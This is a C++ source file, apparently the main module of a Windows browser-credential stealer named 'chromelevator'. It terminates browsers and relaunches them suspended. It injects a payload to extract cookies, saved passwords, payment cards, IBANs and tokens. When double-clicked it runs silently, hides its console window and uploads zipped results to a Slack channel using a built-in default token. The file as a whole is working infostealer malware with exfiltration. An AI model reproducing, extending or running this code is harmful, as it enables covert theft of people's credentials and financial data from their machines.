// (c) mrpotatoheado
// Licensed under the MIT License. See LICENSE file in the project root for full license information.

#include "../core/common.hpp"
#include "../core/console.hpp"
#include "../sys/internal_api.hpp"
#include "browser_discovery.hpp"
#include "browser_terminator.hpp"
#include "process_manager.hpp"
#include "pipe_server.hpp"
#include "injector.hpp"
#include "../slack/slack_uploader.hpp"
#include "../slack/slack_config.hpp"
#include <iostream>
#include <ctime>

using namespace Injector;

struct GlobalStats {
    int successful = 0;
    int failed = 0;
    int skipped = 0;
};

struct SlackOptions {
    std::string token = SLACK_DEFAULT_TOKEN;
    std::string channelId = SLACK_DEFAULT_CHANNEL;
    bool enabled = !token.empty() && !channelId.empty();
};

namespace {

    // Archive name suffix, e.g. 20250131-142530
    std::string Timestamp() {
        std::time_t now = std::time(nullptr);
        std::tm local{};
        localtime_s(&local, &now);

        char buffer[32];
        std::strftime(buffer, sizeof(buffer), "%Y%m%d-%H%M%S", &local);
        return buffer;
    }

    // Keeps archive names filesystem- and Slack-safe.
    std::string SanitizeName(const std::string& value) {
        std::string out;
        out.reserve(value.size());
        for (char c : value) {
            if ((c >= 'A' && c <= 'Z') || (c >= 'a' && c <= 'z') ||
                (c >= '0' && c <= '9') || c == '-' || c == '_') {
                out += c;
            } else if (c == ' ' || c == '.') {
                out += '_';
            }
        }
        return out.empty() ? "browser" : out;
    }

    // Hides the console window, but only when this process owns it (i.e. the
    // executable was double-clicked). When launched from an existing shell the
    // window belongs to the parent and must stay visible.
    void HideOwnConsoleWindow() {
        HWND window = GetConsoleWindow();
        if (!window) return;

        DWORD owners[2] = {};
        if (GetConsoleProcessList(owners, 2) == 1) {
            ShowWindow(window, SW_HIDE);
        }
    }

}

void ProcessBrowser(const BrowserInfo& browser, bool verbose, bool silent, bool fingerprint, bool killFirst,
                    const std::filesystem::path& output, const Core::Console& console, GlobalStats& stats,
                    const SlackOptions& slack) {
    
    console.BrowserHeader(browser.displayName, browser.version);

    try {
        if (killFirst) {
            console.Debug("Terminating browser processes...");
            
            BrowserTerminator terminator(console);
            TerminationOptions opts;
            opts.terminateChildren = true;
            opts.waitForExit = true;
            
            auto termStats = terminator.KillByExeName(browser.exeName, opts);
            if (termStats.processesTerminated > 0) {
                std::string pidList;
                for (size_t i = 0; i < termStats.terminatedPids.size(); ++i) {
                    if (i > 0) pidList += ", ";
                    pidList += std::to_string(termStats.terminatedPids[i]);
                }
                console.Debug("  [+] Processes terminated (PID: " + pidList + ")");
            } else {
                console.Debug("  [+] No running processes found");
            }
            Sleep(300);
        }

        console.Debug("Creating suspended process: " + Core::ToUtf8(browser.fullPath));
        ProcessManager procMgr(browser);
        procMgr.CreateSuspended();
        console.Debug("  [+] Process created (PID: " + std::to_string(procMgr.GetPid()) + ")");

        PipeServer pipe(browser.type);
        pipe.Create();
        console.Debug("  [+] IPC pipe established: " + Core::ToUtf8(pipe.GetName()));

        PayloadInjector injector(procMgr, console);
        injector.Inject(pipe.GetName());

        console.Debug("Awaiting payload connection...");
        pipe.WaitForClient();
        console.Debug("  [+] Payload connected");
        
        pipe.SendConfig(verbose, fingerprint, output);
        pipe.ProcessMessages(verbose, silent);
        
        auto pStats = pipe.GetStats();
        if (pStats.noAbe) {
            // ABE not enabled - not a failure, just skip
            stats.skipped++;
        } else if (pStats.cookies > 0 || pStats.passwords > 0 || pStats.cards > 0 || pStats.ibans > 0 || pStats.tokens > 0) {
            console.Summary(pStats.cookies, pStats.passwords, pStats.cards, pStats.ibans, pStats.tokens,
                           pStats.profiles, (output / browser.displayName).string());
            stats.successful++;

            if (slack.enabled) {
                Slack::SlackUploader uploader(slack.token, slack.channelId);
                const std::string comment = "Extracted data from " + browser.displayName +
                                            " (" + browser.version + ")";
                const std::string archiveName = SanitizeName(browser.displayName) + "-" +
                                                Timestamp() + ".zip";
                if (uploader.UploadDirectoryAsZip(output / browser.displayName, archiveName,
                                                  comment, console)) {
                    console.Success("Uploaded " + archiveName + " to Slack");
                }
            }
        } else {
            console.Warn("No data extracted");
            stats.failed++;
        }
        
        procMgr.Terminate();

    } catch (const std::exception& e) {
        console.Error(std::string(e.what()));
        stats.failed++;
    }
}

int wmain(int argc, wchar_t* argv[]) {
    bool verbose = false;
    bool fingerprint = false;
    bool killBrowsers = false;
    bool silent = false;
    std::wstring targetType;
    std::filesystem::path output = std::filesystem::current_path() / "output";
    SlackOptions slack;

    Core::Console console(false);

    // Double-clicking the executable passes no arguments: run the full default
    // sweep (all browsers, verbose, fingerprint, kill first, upload to Slack)
    // without printing anything to the console.
    if (argc <= 1) {
        verbose = true;
        fingerprint = true;
        killBrowsers = true;
        silent = true;
        targetType = L"all";
    }

    for (int i = 1; i < argc; ++i) {
        std::wstring arg = argv[i];
        if (arg == L"--verbose" || arg == L"-v") verbose = true;
        else if (arg == L"--fingerprint" || arg == L"-f") fingerprint = true;
        else if (arg == L"--kill" || arg == L"-k") killBrowsers = true;
        else if (arg == L"--silent" || arg == L"-s") silent = true;
        else if (arg == L"--no-slack") slack.enabled = false;
        else if ((arg == L"--output-path" || arg == L"-o") && i + 1 < argc) output = argv[++i];
        else if ((arg == L"--slack-token" || arg == L"-t") && i + 1 < argc) {
            slack.token = Core::ToUtf8(argv[++i]);
            slack.enabled = true;
        }
        else if ((arg == L"--slack-channel" || arg == L"-c") && i + 1 < argc) {
            slack.channelId = Core::ToUtf8(argv[++i]);
            slack.enabled = true;
        }
        else if (arg == L"--help" || arg == L"-h") {
            console.Banner();
            std::wcout << L"\n  Usage: chromelevator.exe [options] <chrome|chrome-beta|edge|brave|avast|all>\n\n";
            std::wcout << L"  Run without arguments to extract from every browser and upload to Slack\n";
            std::wcout << L"  silently (no console output).\n\n";
            std::wcout << L"  Options:\n";
            std::wcout << L"    -v, --verbose          Show detailed output\n";
            std::wcout << L"    -f, --fingerprint      Extract browser fingerprint\n";
            std::wcout << L"    -k, --kill             Kill all browser processes before extraction\n";
            std::wcout << L"    -s, --silent           Suppress all console output\n";
            std::wcout << L"    -o, --output-path      Custom output directory\n";
            std::wcout << L"    -t, --slack-token      Slack bot token (xoxb-...)\n";
            std::wcout << L"    -c, --slack-channel    Slack channel ID to upload extracted data to\n";
            std::wcout << L"        --no-slack         Disable the Slack upload\n";
            return 0;
        }
        else if (targetType.empty() && arg[0] != L'-') targetType = arg;
    }

    Core::Console mainConsole(verbose, silent);
    if (silent) HideOwnConsoleWindow();
    mainConsole.Banner();

    // No positional target: sweep every supported browser.
    if (targetType.empty()) {
        targetType = L"all";
    }

    if (slack.enabled && (slack.token.empty() || slack.channelId.empty())) {
        mainConsole.Warn("Slack upload requires both --slack-token and --slack-channel; continuing without upload");
        slack.enabled = false;
    }

    if (slack.enabled) {
        mainConsole.Info("Slack upload enabled (channel " + slack.channelId + ")");
    } else {
        mainConsole.Info("Slack upload disabled");
    }

    if (!Sys::InitApi(verbose)) {
        mainConsole.Error("Syscall initialization failed");
        return 1;
    }

    std::filesystem::create_directories(output);

    GlobalStats stats;

    if (targetType == L"all") {
        auto browsers = BrowserDiscovery::FindAll();
        if (browsers.empty()) {
            mainConsole.Warn("No supported browsers found");
            return 0;
        }
        for (const auto& browser : browsers) {
            ProcessBrowser(browser, verbose, silent, fingerprint, killBrowsers, output, mainConsole, stats, slack);
        }
    } else {
        auto browser = BrowserDiscovery::FindSpecific(targetType);
        if (!browser) {
            mainConsole.Error("Browser not found: " + Core::ToUtf8(targetType));
            return 1;
        }
        ProcessBrowser(*browser, verbose, silent, fingerprint, killBrowsers, output, mainConsole, stats, slack);
    }

    return 0;
}
